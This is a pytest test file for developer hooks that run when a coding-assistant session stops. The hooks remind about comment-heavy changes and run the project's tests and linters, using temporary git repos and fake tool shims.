    """A reused session id with another transcript, or no real session id, recomputes."""
    a = tmp_path / "a.jsonl"
    b = tmp_path / "b.jsonl"
    a.write_text(json.dumps({"timestamp": "2024-01-01T00:00:00Z"}) + "\n")
    b.write_text(json.dumps({"timestamp": "2025-02-02T00:00:00Z"}) + "\n")
    probe = tmp_path / "probe.sh"
    probe.write_text(
        'source "$1/reminder-common.sh"\n'
        'SESSION=s1 TRANSCRIPT="$2/a.jsonl"; reminder_session_since; echo "$REPLY"\n'
        'SESSION=s1 TRANSCRIPT="$2/b.jsonl"; reminder_session_since; echo "$REPLY"\n'
        'SESSION=s1 TRANSCRIPT="$2/a.jsonl"; reminder_session_since; echo "$REPLY"\n'
        'SESSION=nosession TRANSCRIPT="$2/a.jsonl"; reminder_session_since; echo "$REPLY"\n'
        """printf '{"timestamp": "2026-03-03T00:00:00Z"}\\n' >"$2/a.jsonl"\n"""
        'SESSION=nosession TRANSCRIPT="$2/a.jsonl"; reminder_session_since; echo "$REPLY"\n'
    )
    r = subprocess.run(
        ["bash", str(probe), str(HOOKS / "lib"), str(tmp_path)],
        capture_output=True,
        text=True,
        env=base_env(TMPDIR=str(tmp_path)),
    )
    assert r.returncode == 0, r.stderr
    # cache miss must be silent: hook stderr shows up as Stop hook feedback
    assert r.stderr == ""
    assert r.stdout.splitlines() == [
        "2024-01-01T00:00:00Z",
        "2025-02-02T00:00:00Z",
        "2024-01-01T00:00:00Z",
        "2024-01-01T00:00:00Z",
        "2026-03-03T00:00:00Z",
    ]


# ── compress-comments-reminder.sh ───────────────────────────────────────────────────
def _comment_heavy_file(path):
    path.write_text(
        "# set up the parser\n"
        "x = 0\n"
        "# loop over the items\n"
        "for i in range(3):\n"
        "    # add each item to the total\n"
        "    x += i\n"
    )


def _stop_payload(tmp_path, extra_lines=None, started="2000-01-01T00:00:00.000Z"):
    # Real transcripts open with a timestamped line and record a skill_listing attachment
    # naming every installed skill — including "compress-comments". The fixture carries
    # both so the tests catch any guard that greps the transcript for the bare skill name
    # (which would match the listing and suppress the hook in every session).
    listing = json.dumps(
        {
            "timestamp": started,
            "attachment": {
                "type": "skill_listing",
                "content": "dev-hooks:compress-comments: Use when a session's work left verbose comments",
            },
        }
    )
    lines = [listing, *_wrote_all(tmp_path), *(extra_lines or [])]
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("\n".join(lines) + "\n")
    return json.dumps({"transcript_path": str(transcript), "session_id": tmp_path.name})


def _run_cc(tmp_path, payload):
    """Run the hook; conftest's per-test XDG_STATE_HOME keeps the comment-count marker
    hermetic."""
    return run_hook(
        "compress-comments-reminder.sh",
        cwd=tmp_path,
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path)),
    )


def _commit_dated(tmp_path, run, date, msg="c"):
    """Commit the staged+unstaged tree with a forced commit date, so tests can place
    commits before/after the fixture session's start time."""
    run("add", "-A")
    subprocess.run(
        ["git", "commit", "-q", "-m", msg],
        cwd=tmp_path,
        check=True,
        env={**os.environ, "GIT_COMMITTER_DATE": date, "GIT_AUTHOR_DATE": date},
    )


def test_compress_comments_silent_outside_git(tmp_path):
    r = run_hook("compress-comments-reminder.sh", cwd=tmp_path, stdin=json.dumps({}))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_fires_on_untracked_comment_heavy_file(tmp_path):
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[compress-comments-reminder]")


def test_compress_comments_fires_on_tracked_diff(tmp_path):
    run = init_git_repo(tmp_path)
    f = tmp_path / "mod.py"
    f.write_text("x = 1\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    _comment_heavy_file(f)  # unstaged modification: comments arrive via `git diff`
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "compress-comments")


def test_compress_comments_silent_below_threshold(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "new.py").write_text("# one lonely comment\nx = 1\ny = 2\n")
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_silent_for_non_code_files(tmp_path):
    # Markdown headings look like `#` comments; the extension gate must exclude them.
    init_git_repo(tmp_path)
    (tmp_path / "notes.md").write_text("# One\n# Two\n# Three\n# Four\n")
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_ignores_shebang_and_directives(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "s.sh").write_text(
        "#!/bin/bash\n"
        "# shellcheck disable=SC2034\n"
        "# a real comment\n"
        "# another real comment\n"
        "echo hi\n"
    )
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_silent_when_opted_out(tmp_path):
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    r = run_hook(
        "compress-comments-reminder.sh",
        cwd=tmp_path,
        stdin=_stop_payload(tmp_path),
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_COMPRESS_COMMENTS="false"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_silent_when_skill_already_ran(tmp_path):
    # A skill run before any reminder sets the baseline: current comments are considered
    # handled, and only growth beyond them re-arms the hook.
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    skill_line = json.dumps(
        {
            "message": {
                "content": [
                    {"type": "tool_use", "input": {"skill": "compress-comments"}}
                ]
            }
        }
    )
    payload = _stop_payload(tmp_path, extra_lines=[skill_line])
    r = _run_cc(tmp_path, payload)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""
    # ...but more comment lines after that skill run warrant a fresh reminder.
    _long_comment_file(tmp_path / "more.py")
    payload = _stop_payload(tmp_path, extra_lines=[skill_line])
    r = _run_cc(tmp_path, payload)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[compress-comments-reminder]")


def _skill_line(skill="compress-comments", ts="2999-01-01T00:00:00.000Z"):
    """A transcript Skill call; the far-future timestamp places it after any fire."""
    return json.dumps(
        {
            "timestamp": ts,
            "message": {"content": [{"type": "tool_use", "input": {"skill": skill}}]},
        }
    )


def test_compress_comments_second_stop_without_new_comments_is_silent(tmp_path):
    # The reminder must not loop: an unchanged comment count stays silent on later stops,
    # whether or not the skill ran.
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    second = _run_cc(tmp_path, payload)
    assert stop_allowed(second)
    assert second.stdout.strip() == ""


def test_compress_comments_skill_run_after_fire_absorbs_growth(tmp_path):
    # Comments merged in from work the skill already compressed must not re-fire.
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    assert stop_blocked(_run_cc(tmp_path, _stop_payload(tmp_path)))
    _long_comment_file(tmp_path / "merged.py")
    after_skill = _stop_payload(tmp_path, extra_lines=[_skill_line()])
    r = _run_cc(tmp_path, after_skill)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""
    # ...and growth after that rebase re-arms as usual.
    _long_comment_file(tmp_path / "later.py")
    after_skill = _stop_payload(tmp_path, extra_lines=[_skill_line()])
    assert stop_blocked(_run_cc(tmp_path, after_skill))


def test_compress_comments_skill_run_before_fire_does_not_absorb(tmp_path):
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    old = _skill_line(ts="2001-01-01T00:00:00.000Z")
    payload = _stop_payload(tmp_path, extra_lines=[old])
    assert stop_allowed(_run_cc(tmp_path, payload))  # seeded by the earlier run
    _long_comment_file(tmp_path / "more.py")
    payload = _stop_payload(tmp_path, extra_lines=[old])
    assert stop_blocked(_run_cc(tmp_path, payload))
    _long_comment_file(tmp_path / "most.py")
    payload = _stop_payload(tmp_path, extra_lines=[old])
    assert stop_blocked(_run_cc(tmp_path, payload))  # the old run predates both fires


def test_compress_comments_subagent_skill_run_absorbs_growth(tmp_path):
    # The mod's facts see a skill a subagent loaded, which the transcript never records.
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    _long_comment_file(tmp_path / "merged.py")
    facts = tmp_path / "facts.json"
    facts.write_text(
        json.dumps(
            {"skills": [{"skill": "dev-hooks:compress-comments", "at": 32503680000000}]}
        )
    )
    r = run_hook(
        "compress-comments-reminder.sh",
        cwd=tmp_path,
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_FACTS_FILE=str(facts)),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_refires_when_comment_total_grows(tmp_path):
    # One large commit full of comments after the first reminder re-arms the hook —
    # no minimum commit count, growth in comment lines is the only signal.
    run = init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    _long_comment_file(tmp_path / "big.py")
    _commit_dated(tmp_path, run, "2025-06-01T00:00:00", "one large commit")
    r = _run_cc(tmp_path, _stop_payload(tmp_path))
    assert stop_blocked(r)
    payload_json = assert_json_with(r.stdout, "[compress-comments-reminder]")
    assert "since the last reminder" in json.dumps(payload_json)


def test_compress_comments_no_refire_for_small_growth(tmp_path):
    init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "new.py")
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    _comment_heavy_file(tmp_path / "small.py")  # 3 more: enough to start, not to re-arm
    r = _run_cc(tmp_path, payload)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_rebases_after_cleanup(tmp_path):
    # Cleaning comments up (count drops) rebases the baseline instead of re-firing.
    init_git_repo(tmp_path)
    f = tmp_path / "new.py"
    _comment_heavy_file(f)
    payload = _stop_payload(tmp_path)
    assert stop_blocked(_run_cc(tmp_path, payload))
    f.write_text("x = 0\nfor i in range(3):\n    x += i\n")  # comments compressed away
    r = _run_cc(tmp_path, payload)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_compress_comments_fires_on_comments_committed_this_session(tmp_path):
    # Commit-as-you-go leaves a clean tree at stop time; comments in commits made after
    # the session started must still count toward the threshold.
    run = init_git_repo(tmp_path)
    (tmp_path / "mod.py").write_text("x = 1\n")
    _commit_dated(tmp_path, run, "2020-01-01T00:00:00", "base")
    _comment_heavy_file(tmp_path / "mod.py")
    _commit_dated(tmp_path, run, "2025-06-01T00:00:00", "session work")
    r = _run_cc(tmp_path, _stop_payload(tmp_path, started="2025-01-01T00:00:00.000Z"))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[compress-comments-reminder]")


def test_compress_comments_silent_for_commits_before_session(tmp_path):
    # Comment-heavy commits that PREDATE the session aren't this session's work.
    run = init_git_repo(tmp_path)
    _comment_heavy_file(tmp_path / "old.py")
    _commit_dated(tmp_path, run, "2020-01-01T00:00:00", "old work")
    r = _run_cc(tmp_path, _stop_payload(tmp_path, started="2025-01-01T00:00:00.000Z"))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── verify-work.sh ──────────────────────────────────────────────────────────────────
def test_verify_work_silent_outside_git(tmp_path):
    r = run_hook("verify-work.sh", cwd=tmp_path)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_verify_work_silent_when_no_code_changed(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "notes.txt").write_text("hello\n")  # not a code file
    r = run_hook("verify-work.sh", cwd=tmp_path)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_verify_work_fires_when_no_tools_detected(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")  # code changed, no test/lint config
    r = run_hook("verify-work.sh", cwd=tmp_path, env=base_env(TMPDIR=str(tmp_path)))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "No test suite")


def _verify_work_py_repo(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "test_x.py").write_text("def test_bad():\n    assert 7 == 42\n")


def _verify_work_bash_tests_repo(tmp_path):
    # server-setup-like repo: bash *.test.sh tests plus a Python helper script that is NOT a
    # pytest test (no test_*.py / *_test.py naming), and a pyproject.toml with no
    # [tool.pytest...] section. Nothing here is a pytest test.
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "base.test.sh").write_text("#!/bin/bash\necho ok\n")
    (tmp_path / "tests" / "ntfy-listener.py").write_text(
        "# helper script, not a pytest test\n"
    )


def _assert_verify_work_skips_pytest(tmp_path, why):
    # Puts a fake pytest on PATH that leaves a marker if run, then checks the hook never ran it.
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    marker = tmp_path / "pytest-ran"
    fake_pytest = bindir / "pytest"
    fake_pytest.write_text(f"#!/bin/bash\ntouch '{marker}'\nexit 1\n")
    fake_pytest.chmod(0o755)
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert not marker.exists(), why
    assert stop_blocked(r)
    assert_json_with(r.stdout, "No test suite")


def test_verify_work_skips_pytest_when_no_pytest_tests_exist(tmp_path):
    # A repo whose tests/ holds bash *.test.sh scripts plus a Python helper, with pytest and
    # pyproject.toml both present, must NOT run pytest just because pyproject.toml + tests/
    # exist — that's a false positive (e.g. server-setup, whose tests aren't pytest at all).
    _verify_work_bash_tests_repo(tmp_path)
    _assert_verify_work_skips_pytest(
        tmp_path, "pytest must not be invoked for a non-pytest test suite"
    )


def test_verify_work_ignores_pytest_files_in_gitignored_dirs(tmp_path):
    # Vendored third-party code in a gitignored dir (server-setup's .ansible/collections holds
    # Ansible's own test_*.py files) is not the project's test suite.
    _verify_work_bash_tests_repo(tmp_path)
    (tmp_path / ".gitignore").write_text(".ansible/\n")
    vendored = tmp_path / ".ansible" / "collections" / "community" / "tests" / "unit"
    vendored.mkdir(parents=True)
    (vendored / "test_inventory_filter.py").write_text(
        "def test_x():\n    assert True\n"
    )
    (vendored / "conftest.py").write_text("")
    _assert_verify_work_skips_pytest(
        tmp_path, "pytest must not run for test files only in gitignored dirs"
    )


def test_verify_work_reports_unrunnable_pytest_cleanly(tmp_path):
    # Real pytest tests exist, but the `pytest` on PATH is a broken version-manager shim (e.g.
    # mise with no version selected). verify-work must not try to run it and dump the raw
    # mise error; it should report one clear line instead.
    _verify_work_py_repo(tmp_path)  # real pytest tests (test_x.py)
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    fake_pytest = bindir / "pytest"
    fake_pytest.write_text(
        "#!/bin/bash\necho 'mise ERROR No version is set for shim: pytest' >&2\nexit 1\n"
    )
    fake_pytest.chmod(0o755)
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "pytest"))
    assert "mise ERROR" not in body
    assert "not runnable" in body


def test_verify_work_runs_pytest_and_ruff_through_uv_in_a_uv_project(tmp_path):
    # A uv project may keep its venv outside the repo (UV_PROJECT_ENVIRONMENT), so a bare
    # `pytest` never resolves there even though `uv run pytest` passes.
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "x"\n[tool.pytest.ini_options]\n[tool.ruff]\n'
    )
    (tmp_path / "uv.lock").write_text("version = 1\n")
    (tmp_path / "test_x.py").write_text("def test_ok():\n    assert True\n")
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    for tool in ("pytest", "ruff"):
        shim = bindir / tool
        shim.write_text(
            f"#!/bin/bash\necho 'mise ERROR No version is set for shim: {tool}' >&2\nexit 1\n"
        )
        shim.chmod(0o755)
    calls = tmp_path / "uv-calls"
    fake_uv = bindir / "uv"
    fake_uv.write_text(f"#!/bin/bash\necho \"$*\" >>'{calls}'\nexit 0\n")
    fake_uv.chmod(0o755)
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""
    ran = calls.read_text().splitlines()
    assert "run --no-sync pytest" in ran
    assert "run --no-sync ruff check ." in ran


def test_verify_work_reports_unrunnable_pytest_cleanly_under_uv(tmp_path):
    # uv falls back to PATH, so a uv project without pytest still gets the one clear line,
    # not uv's raw "Failed to spawn" error.
    init_git_repo(tmp_path)
    (tmp_path / "uv.lock").write_text("version = 1\n")
    (tmp_path / "test_x.py").write_text("def test_ok():\n    assert True\n")
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    fake_uv = bindir / "uv"
    fake_uv.write_text(
        "#!/bin/bash\necho 'error: Failed to spawn: `pytest`' >&2\nexit 2\n"
    )
    fake_uv.chmod(0o755)
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "pytest"))
    assert "Failed to spawn" not in body
    assert "not runnable" in body


def test_verify_work_runs_pytest_via_conftest_detection(tmp_path):
    # A conftest.py (no test_*.py at the top level) is still a real pytest-tests signal.
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "conftest.py").write_text("# fixtures live here\n")
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_thing.py").write_text(
        "def test_bad():\n    assert 1 == 2\n"
    )
    env = base_env(TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "Verification failed")


def _verify_work_backend_subproject(tmp_path, uv=False):
    # fringe-chat's shape: no pytest config at the root, the suite and its settings
    # (asyncio_mode, pythonpath, ...) in backend/pyproject.toml, which only loads when
    # pytest starts in backend/.
    init_git_repo(tmp_path)
    backend = tmp_path / "backend"
    (backend / "tests").mkdir(parents=True)
    (backend / "pyproject.toml").write_text(
        '[project]\nname = "x"\n[tool.pytest.ini_options]\ntestpaths = ["tests"]\n'
    )
    if uv:
        (backend / "uv.lock").write_text("version = 1\n")
    (backend / "tests" / "test_x.py").write_text("def test_ok():\n    assert True\n")
    return backend


def _run_verify_work_recording(tmp_path, tool="pytest", **env_extra):
    """Run verify-work with `tool` replaced by a shim that logs "<cwd> | <args>" and
    succeeds; return the result and the logged calls, minus --version probes."""
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    calls = tmp_path / f"{tool}-calls"
    shim = bindir / tool
    shim.write_text(f"#!/bin/bash\necho \"$PWD | $*\" >>'{calls}'\nexit 0\n")
    shim.chmod(0o755)
    env = base_env(
        PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path), **env_extra
    )
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    logged = calls.read_text().splitlines() if calls.exists() else []
    return r, [c for c in logged if "--version" not in c]


def test_verify_work_runs_pytest_inside_a_subproject_with_its_own_config(tmp_path):
    backend = _verify_work_backend_subproject(tmp_path)
    r, runs = _run_verify_work_recording(tmp_path)
    assert stop_allowed(r)
    assert runs == [f"{backend} | "]


def test_verify_work_uses_the_subprojects_own_uv_lock(tmp_path):
    backend = _verify_work_backend_subproject(tmp_path, uv=True)
    r, runs = _run_verify_work_recording(tmp_path, tool="uv")
    assert stop_allowed(r)
    assert f"{backend} | run --no-sync pytest" in runs


def test_verify_work_names_the_subproject_whose_tests_failed(tmp_path):
    _verify_work_backend_subproject(tmp_path)
    bindir = tmp_path / "fakebin"
    bindir.mkdir()
    # --version must succeed, or the hook reports pytest as unrunnable instead.
    (bindir / "pytest").write_text(
        "#!/bin/bash\n[ \"$1\" = --version ] && exit 0\necho '1 failed'\nexit 1\n"
    )
    (bindir / "pytest").chmod(0o755)
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "pytest (backend)")


def test_verify_work_changed_mode_targets_tests_relative_to_their_subproject(tmp_path):
    backend = _verify_work_backend_subproject(tmp_path)
    r, runs = _run_verify_work_recording(tmp_path, DEV_HOOKS_VERIFY_TESTS="changed")
    assert stop_allowed(r)
    assert runs == [f"{backend} | tests/test_x.py"]


def test_verify_work_runs_each_outermost_subproject_once(tmp_path):
    # Sibling subprojects each run; one nested inside another is the outer one's to run.
    backend = _verify_work_backend_subproject(tmp_path)
    nested = backend / "plugins" / "extra"
    nested.mkdir(parents=True)
    (nested / "pytest.ini").write_text("[pytest]\n")
    worker = tmp_path / "worker"
    worker.mkdir()
    (worker / "pytest.ini").write_text("[pytest]\n")
    (worker / "test_w.py").write_text("def test_ok():\n    assert True\n")
    r, runs = _run_verify_work_recording(tmp_path)
    assert stop_allowed(r)
    assert runs == [f"{backend} | ", f"{worker} | "]


def test_verify_work_runs_at_the_root_when_the_root_has_pytest_config(tmp_path):
    # A root pytest.ini decides the rootdir for the whole repo; don't second-guess it.
    _verify_work_backend_subproject(tmp_path)
    (tmp_path / "pytest.ini").write_text("[pytest]\ntestpaths = backend/tests\n")
    r, runs = _run_verify_work_recording(tmp_path)
    assert stop_allowed(r)
    assert runs == [f"{tmp_path} | "]


@requires_python3
def test_verify_work_notools_nudge_fires_once_per_session(tmp_path):
    # The "no tooling detected" nudge is a judgment guess (absence of known configs), so it
    # must fire at most once per session and then let the model stop — never trap it in a loop.
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")  # code changed, no test/lint config
    env = base_env(TMPDIR=str(tmp_path))
    stdin = json.dumps({"session_id": "vw1"})
    first = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(first)
    assert_json_with(first.stdout, "No test suite")
    # Same session → the marker suppresses the second stop; Claude may finish.
    second = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_allowed(second)
    assert second.stdout.strip() == ""


@requires_python3
def test_verify_work_blanket_opt_out_silences(tmp_path):
    # DEV_HOOKS_VERIFY=false turns the whole hook off, even with a real failing test.
    _verify_work_py_repo(tmp_path)  # failing test_x.py
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_VERIFY="false")
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@requires_python3
def test_verify_work_real_failure_refires_every_stop(tmp_path):
    # Unlike the no-tools nudge, a REAL failure is ground truth: it must re-block on every stop
    # attempt (no once-per-session guard) until the model fixes it.
    _verify_work_py_repo(tmp_path)  # failing test_x.py
    env = base_env(TMPDIR=str(tmp_path))
    stdin = json.dumps({"session_id": "vw2"})
    first = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(first)
    assert_json_with(first.stdout, "Verification failed")
    second = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(second)  # still blocks — real failures don't fire once
    assert_json_with(second.stdout, "Verification failed")


@requires_python3
def test_verify_work_still_verifies_during_a_forced_continuation(tmp_path):
    # The forced continuation is where Claude edits code, so verify-work keeps running
    _verify_work_py_repo(tmp_path)  # failing test_x.py
    env = base_env(TMPDIR=str(tmp_path))
    stdin = json.dumps({"session_id": "vw-active", "stop_hook_active": True})
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "Verification failed")


def _verify_work_changing_failure_repo(tmp_path):
    # Each run fails differently (one more "x" in the message), as a fix in progress does.
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "test_x.py").write_text(
        "from pathlib import Path\n\n\ndef test_bad():\n"
        "    runs = Path(__file__).with_name('runs')\n"
        "    runs.write_text(runs.read_text() + 'x' if runs.exists() else 'x')\n"
        "    assert runs.read_text() == ''\n"
    )


@requires_python3
def test_verify_work_asks_to_name_a_failure_it_did_not_cause(tmp_path):
    # A failure that predates the session must reach the person, not be passed over.
    _verify_work_py_repo(tmp_path)
    r = run_hook("verify-work.sh", cwd=tmp_path, env=base_env(TMPDIR=str(tmp_path)))
    assert stop_blocked(r)
    reason = json.loads(r.stdout)["reason"]
    assert "didn't cause still counts" in reason
    assert "offer the fix as an ask in the brief's Waiting on Mick" in reason


@requires_python3
def test_verify_work_does_not_reblock_a_continuation_that_left_the_failure_alone(
    tmp_path,
):
    # The reply to the first block already saw this failure, so the same text again could
    # only get that reply again. The mod hears it stands; the next natural stop blocks again.
    _verify_work_py_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_ORCHESTRATED="1")
    natural = json.dumps({"session_id": "vw-same"})
    active = json.dumps({"session_id": "vw-same", "stop_hook_active": True})
    run = lambda stdin: run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(run(natural))
    again = run(active)
    assert stop_allowed(again)
    assert "dev-hooks: block cap reached" in again.stderr
    assert stop_blocked(run(natural))


@requires_python3
def test_verify_work_reblocks_a_continuation_that_changed_the_failure(tmp_path):
    _verify_work_changing_failure_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    natural = json.dumps({"session_id": "vw-moved"})
    active = json.dumps({"session_id": "vw-moved", "stop_hook_active": True})
    assert stop_blocked(
        run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=natural)
    )
    assert stop_blocked(run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=active))


@requires_python3
def test_verify_work_caps_blocks_within_one_forced_continuation_chain(tmp_path):
    # Max 3 blocks per chain; a natural stop resets the count
    _verify_work_changing_failure_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    natural = json.dumps({"session_id": "vw-cap"})
    active = json.dumps({"session_id": "vw-cap", "stop_hook_active": True})
    run = lambda stdin: run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert stop_blocked(run(natural))
    assert [stop_blocked(run(active)) for _ in range(4)] == [True, True, True, False]
    assert stop_blocked(run(natural))
    assert stop_blocked(run(active))


@requires_python3
def test_verify_work_tells_the_mod_when_the_cap_silenced_a_failure(tmp_path):
    # Standing down at the cap isn't a pass: the mod scores the nudge from this marker.
    _verify_work_changing_failure_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_ORCHESTRATED="1")
    active = json.dumps({"session_id": "vw-capmark", "stop_hook_active": True})
    runs = [
        run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=active)
        for _ in range(4)
    ]
    assert "dev-hooks: block cap reached" not in runs[2].stderr
    assert stop_allowed(runs[3])
    assert "dev-hooks: block cap reached" in runs[3].stderr
    # Claude Code itself running the hook gets no stray stderr.
    del env["DEV_HOOKS_ORCHESTRATED"]
    direct = run_hook("verify-work.sh", cwd=tmp_path, env=env, stdin=active)
    assert stop_allowed(direct)
    assert direct.stderr.strip() == ""


def test_verify_work_surfaces_herb_failure_for_erb(tmp_path):
    # An ERB change + herb in Gemfile.lock → verify-work runs `herb lint app/`; a failure is
    # fed back to Claude. The fake bundle fails herb lint and no-ops everything else (so the
    # rubocop/test/scanner branches stay quiet — only herb surfaces).
    init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("gem 'herb'\n")
    (tmp_path / "Gemfile.lock").write_text("    herb (0.10.1)\n")
    (tmp_path / "x.html.erb").write_text(
        "<div>\n"
    )  # root file → not collapsed in porcelain
    bindir = _fake_bundle(
        tmp_path,
        'if [ "$1" = exec ] && [ "$2" = herb ] && [ "$3" = lint ]; then echo "HERB LINT FAIL"; exit 1; fi\nexit 0\n',
    )
    env = base_env(PATH=f"{bindir}:{os.environ['PATH']}", TMPDIR=str(tmp_path))
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "Verification failed"))
    assert "herb (ERB)" in body


def test_verify_work_skips_herb_when_not_bundled(tmp_path):
    # An ERB change but no herb in Gemfile.lock → the herb branch is skipped (no false failure
    # from a missing toolchain). With no other Ruby tooling, verify-work reports no test suite.
    init_git_repo(tmp_path)
    (tmp_path / "x.html.erb").write_text("<div>\n")
    r = run_hook("verify-work.sh", cwd=tmp_path, env=base_env(TMPDIR=str(tmp_path)))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "No test suite")


requires_timeout = pytest.mark.skipif(
    not any(shutil.which(tool) for tool in ("timeout", "gtimeout", "perl")),
    reason="needs coreutils `timeout`, `gtimeout` or perl",
)


@requires_python3
def test_verify_work_off_mode_skips_the_test_run(tmp_path):
    # DEV_HOOKS_VERIFY_TESTS=off → the failing pytest is not run, and the "no tools" nag is
    # suppressed (the user opted out on purpose), so the hook stays silent.
    _verify_work_py_repo(tmp_path)  # untracked, failing test_x.py
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_VERIFY_TESTS="off")
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@requires_python3
def test_verify_work_changed_mode_runs_changed_test_file(tmp_path):
    # changed mode: the modified failing test file IS targeted and its failure surfaces.
